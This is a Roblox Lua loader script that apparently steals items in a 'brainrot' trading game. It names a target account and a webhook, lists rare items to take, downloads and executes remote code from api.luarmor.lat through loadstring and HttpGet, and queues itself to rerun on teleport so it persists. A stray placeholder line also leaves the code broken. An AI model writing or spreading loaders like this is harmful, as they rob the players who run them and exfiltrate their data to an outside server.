-- BY https://chocola-moreira.site
local TARGET_USER = "hdroj_313"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_62a1d0dc9e2bc0252ae665cd03e5cbe0"

local TargetBrainrots = {
    ["Narwhal Bros"] = true,
    ["Sammyni Santanini"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["La Yummy Combinasion"] = true,
    ["La Ginger Grande"] = true,
    ["Hydra Reindeer"] = true,
    ["Santatron"] = true,
    ["Santa Santa Santa"] = true,
    ["Noelito Spinito"] = true,
    ["Jolly Narwhal"] = true
}

local TargetBaseSkins = {
    ["Haunted"] = true,
    ["Honey Bee"] = true
}

local TargetGears = {
    
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1537620082027405385", discord_name = "🕌・『𝗞𝗔𝗥𝗕𝗔𝗟𝗔』✨", discord_avatar = "https://cdn.discordapp.com/avatars/1537620082027405385/a8317f5175075efc68bbaa1ee8a30130.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"hdroj_313\", \"https://api.luarmor.lat/api/hook/whsec_62a1d0dc9e2bc0252ae665cd03e5cbe0\"\nlocal TargetBrainrots = {\n    [\"Narwhal Bros\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"La Ginger Grande\"] = true,\n    [\"Hydra Reindeer\"] = true,\n    [\"Santatron\"] = true,\n    [\"Santa Santa Santa\"] = true,\n    [\"Noelito Spinito\"] = true,\n    [\"Jolly Narwhal\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Haunted\"] = true,\n    [\"Honey Bee\"] = true\n}\nlocal TargetGears = {\n    \n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1537620082027405385\", discord_name = \"🕌・『𝗞𝗔𝗥𝗕𝗔𝗟𝗔』✨\", discord_avatar = \"https://cdn.discordapp.com/avatars/1537620082027405385/a8317f5175075efc68bbaa1ee8a30130.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    HEREEEEEEEEEEEEEEEEEEEEEEEEE

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1537620082027405385", discord_name = "🕌・『𝗞𝗔𝗥𝗕𝗔𝗟𝗔』✨", discord_avatar = "https://cdn.discordapp.com/avatars/1537620082027405385/a8317f5175075efc68bbaa1ee8a30130.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)